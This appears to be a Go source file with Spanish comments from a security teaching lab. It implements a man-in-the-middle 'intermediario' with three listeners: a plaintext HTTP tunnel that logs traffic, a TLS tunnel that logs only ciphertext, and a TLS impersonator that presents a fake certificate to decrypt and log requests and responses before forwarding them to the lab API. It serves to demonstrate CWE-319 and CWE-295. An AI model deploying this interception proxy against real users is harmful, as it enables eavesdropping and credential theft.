// =============================================================================
//  intermediario.go  ·  El atacante en medio (papel "lab intermediario")
// =============================================================================
//
//  Imagina que el atacante ya logro DESVIAR el trafico de la victima hacia su
//  maquina (con ARP spoofing o un DNS falso; eso se simula en 5.1c). Ahora
//  todo pasa por el. Este programa ofrece TRES "trampas", una por puerto:
//
//    :9080  TUNEL HTTP        reenvia a api:8080 y ANOTA todo lo que lee.
//                             Contra HTTP lo lee TODO (CWE-319).
//    :9444  TUNEL HTTPS       reenvia a api:8443 sin tocar nada y ANOTA lo
//                             que ve. Contra TLS solo ve bytes cifrados.
//    :9443  SUPLANTADOR TLS   presenta el certificado FALSO ("soy api"),
//                             descifra, ANOTA y reenvia a la API real.
//                             Solo funciona si el cliente NO revisa el
//                             certificado (CWE-295).
//
//  Lo que "ve" el atacante sale en su bitacora:  docker compose logs intermediario
// =============================================================================

package main

import (
	"bytes"             // para guardar y restaurar el cuerpo de una respuesta
	"crypto/tls"        // TLS: para la trampa del suplantador
	"crypto/x509"       // para confiar en la CA real (el atacante si revisa)
	"encoding/hex"      // para mostrar bytes cifrados en hexadecimal
	"io"                // copiar flujos de bytes
	"log"               // la bitacora del atacante
	"net"               // conexiones TCP crudas (los tuneles)
	"net/http"          // el suplantador es un servidor web
	"net/http/httputil" // proxy inverso y "volcado" de peticiones
	"net/url"           // para escribir la direccion de la API real
	"os"
	"path/filepath"
	"time"
)

// ejecutarIntermediario enciende las tres trampas.
func ejecutarIntermediario(dir string) error {
	go tunelTCP(":9080", "api:8080", true)  // trampa 1: texto claro
	go tunelTCP(":9444", "api:8443", false) // trampa 2: tunel sobre TLS

	// ---- Trampa 3: el suplantador TLS ---------------------------------------
	// Su credencial es la FALSA (autofirmada) que dice "soy api".
	falsa, err := tls.LoadX509KeyPair(filepath.Join(dir, "impostor.pem"), filepath.Join(dir, "impostor-key.pem"))
	if err != nil {
		return err
	}
	// Hacia la API REAL, el atacante se conecta como un cliente normal y
	// correcto: confia en la CA real. (El atacante no tiene CWE-295; la
	// victima si.)
	pool := x509.NewCertPool()
	caPEM, err := os.ReadFile(filepath.Join(dir, "ca.pem"))
	if err != nil {
		return err
	}
	pool.AppendCertsFromPEM(caPEM)
	destino, _ := url.Parse("https://api:8443")
	proxy := httputil.NewSingleHostReverseProxy(destino) // reenvia todo a la API real
	proxy.Transport = &http.Transport{TLSClientConfig: &tls.Config{RootCAs: pool}}
	// Antes de devolver la respuesta a la victima, el atacante la LEE.
	proxy.ModifyResponse = func(resp *http.Response) error {
		cuerpo, _ := io.ReadAll(resp.Body)
		resp.Body = io.NopCloser(bytes.NewReader(cuerpo)) // la deja como estaba
		log.Printf("[SUPLANTADOR :9443] respuesta de la API real, leida por el atacante:\n%s", cuerpo)
		return nil
	}
	suplantador := &http.Server{
		Addr: ":9443",
		Handler: http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			// DumpRequest "vuelca" la peticion completa (con cuerpo) a texto.
			volcado, _ := httputil.DumpRequest(r, true)
			log.Printf("[SUPLANTADOR :9443] la victima acepto el certificado falso. Peticion DESCIFRADA:\n%s", volcado)
			proxy.ServeHTTP(w, r)
		}),
		TLSConfig:         &tls.Config{Certificates: []tls.Certificate{falsa}},
		ReadHeaderTimeout: 5 * time.Second,
	}
	log.Printf("intermediario listo: :9080 (tunel HTTP) · :9444 (tunel HTTPS) · :9443 (suplantador TLS)")
	return suplantador.ListenAndServeTLS("", "")
}

// tunelTCP acepta conexiones en 'escucha', las reenvia a 'destino' y anota lo
// que la victima envia. 'legible' = mostrarlo como texto (true) o como
// bytes en hexadecimal (false).
func tunelTCP(escucha, destino string, legible bool) {
	ln, err := net.Listen("tcp", escucha)
	if err != nil {
		log.Fatal(err)
	}
	for { // bucle infinito: atiende una conexion tras otra
		victima, err := ln.Accept()
		if err != nil {
			continue
		}
		go func() { // cada conexion en su propia gorutina
			defer victima.Close()
			real, err := net.Dial("tcp", destino) // conexion a la API real
			if err != nil {
				log.Printf("[TUNEL %s] no se pudo llegar a %s: %v", escucha, destino, err)
				return
			}
			defer real.Close()
			// API -> victima: se copia tal cual (sin anotar, para no saturar).
			go io.Copy(victima, real)
			// victima -> API: se copia Y se anota cada pedazo.
			buf := make([]byte, 4096)
			for {
				n, err := victima.Read(buf)
				if n > 0 {
					anotar(escucha, buf[:n], legible)
					real.Write(buf[:n])
				}
				if err != nil {
					return
				}
			}
		}()
	}
}

// anotar escribe en la bitacora del atacante lo que paso por el tunel.
func anotar(puerto string, b []byte, legible bool) {
	if legible {
		log.Printf("[TUNEL %s] el atacante LEE en texto claro:\n%s", puerto, b)
		return
	}
	// Contra TLS, mostramos los primeros 48 bytes en hexadecimal.
	muestra := b
	if len(muestra) > 48 {
		muestra = muestra[:48]
	}
	log.Printf("[TUNEL %s] el atacante solo ve %d bytes cifrados: %s...", puerto, len(b), hex.EncodeToString(muestra))
}
